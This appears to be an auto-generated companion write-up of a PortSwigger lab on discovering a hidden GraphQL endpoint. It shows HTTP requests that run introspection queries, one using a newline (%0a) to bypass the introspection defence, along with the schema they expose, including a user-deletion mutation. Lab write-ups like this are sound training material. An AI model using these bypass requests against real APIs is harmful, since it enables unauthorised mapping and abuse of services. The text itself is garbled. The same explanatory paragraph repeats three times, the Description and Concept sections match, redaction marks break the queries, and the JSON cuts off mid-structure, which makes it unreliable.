# Finding a hidden GraphQL endpoint

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8A1FA24DAE607919`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Testing-GraphQL-APIs/GraphQL-3/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Testing-GraphQL-APIs/GraphQL-3/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Discovering GraphQL endpoint, and bypassing introspection defense! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Discovering GraphQL endpoint, and bypassing introspection defense! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Finding a hidden GraphQL endpoint and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Burp Suite HTTP history: In here, we can see the web application is an E-commerce website, and there's no GraphQL queries have been made. To find a GraphQL endpoint, we can send <REDACTED_FLAG> to any GraphQL endpoint, it will include the string {"data": {"typename": "query"}} somewhere in its response. This is known as a universal query, and is a useful tool in probing whether a URL corresponds to a GraphQL service. The query works because every GraphQL endpoint has a reserved field

Documented artifact:
GET /api?query={__schema{<REDACTED_FLAG>}} HTTP/2

**Expected:** {
    "query": "query{__schema
    {<REDACTED_FLAG>}}"
}
...
{
  "data": {
    "__schema": {
      "types": [
        [...]
        {
          "name": "DeleteOrganizationUserInput",
          "fields": null
        },
        {
          "name": "DeleteOrganizationUserResponse",
          "fields": [
            {
              "name": "user",
              "args": []
            }
          ]
        },
        [...]
        {
          "name": "User",
          "fields": [
            {
              "name": "id",
              "args": []
            },
            {
              "name": "username",
              "args": []
            }
          ]
        },
        [...]
        {
          "name": "mutation",
          "fields": [
            {
              "name": "deleteOrganizationUser",
              "args": [
                {
                  "name": "input",
                  "description": null,
                  "type": {
                    "name": "DeleteOrganizationUserInput",
                    "kind": "INPUT_OBJECT",

### exploitation: Exploitation (command 2)

Home page: Burp Suite HTTP history: In here, we can see the web application is an E-commerce website, and there's no GraphQL queries have been made. To find a GraphQL endpoint, we can send <REDACTED_FLAG> to any GraphQL endpoint, it will include the string {"data": {"typename": "query"}} somewhere in its response. This is known as a universal query, and is a useful tool in probing whether a URL corresponds to a GraphQL service. The query works because every GraphQL endpoint has a reserved field

Documented artifact:
GET /api?query={__schema%<REDACTED_FLAG>}} HTTP/2

**Expected:** {
    "query": "query{__schema
    {<REDACTED_FLAG>}}"
}
...
{
  "data": {
    "__schema": {
      "types": [
        [...]
        {
          "name": "DeleteOrganizationUserInput",
          "fields": null
        },
        {
          "name": "DeleteOrganizationUserResponse",
          "fields": [
            {
              "name": "user",
              "args": []
            }
          ]
        },
        [...]
        {
          "name": "User",
          "fields": [
            {
              "name": "id",
              "args": []
            },
            {
              "name": "username",
              "args": []
            }
          ]
        },
        [...]
        {
          "name": "mutation",
          "fields": [
            {
              "name": "deleteOrganizationUser",
              "args": [
                {
                  "name": "input",
                  "description": null,
                  "type": {
                    "name": "DeleteOrganizationUserInput",
                    "kind": "INPUT_OBJECT",

### exploitation: Exploitation (command 3)

Home page: Burp Suite HTTP history: In here, we can see the web application is an E-commerce website, and there's no GraphQL queries have been made. To find a GraphQL endpoint, we can send <REDACTED_FLAG> to any GraphQL endpoint, it will include the string {"data": {"typename": "query"}} somewhere in its response. This is known as a universal query, and is a useful tool in probing whether a URL corresponds to a GraphQL service. The query works because every GraphQL endpoint has a reserved field

Documented artifact:
GET /api?query={__schema%0a{types{name,fields{name,args{name,description,type{name,kind,ofType{name,kind}}}}}}} HTTP/2

**Expected:** {
    "query": "query{__schema
    {<REDACTED_FLAG>}}"
}
...
{
  "data": {
    "__schema": {
      "types": [
        [...]
        {
          "name": "DeleteOrganizationUserInput",
          "fields": null
        },
        {
          "name": "DeleteOrganizationUserResponse",
          "fields": [
            {
              "name": "user",
              "args": []
            }
          ]
        },
        [...]
        {
          "name": "User",
          "fields": [
            {
              "name": "id",
              "args": []
            },
            {
              "name": "username",
              "args": []
            }
          ]
        },
        [...]
        {
          "name": "mutation",
          "fields": [
            {
              "name": "deleteOrganizationUser",
              "args": [
                {
                  "name": "input",
                  "description": null,
                  "type": {
                    "name": "DeleteOrganizationUserInput",
                    "kind": "INPUT_OBJECT",

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Testing-GraphQL-APIs/GraphQL-3/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Testing-GraphQL-APIs/GraphQL-3/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
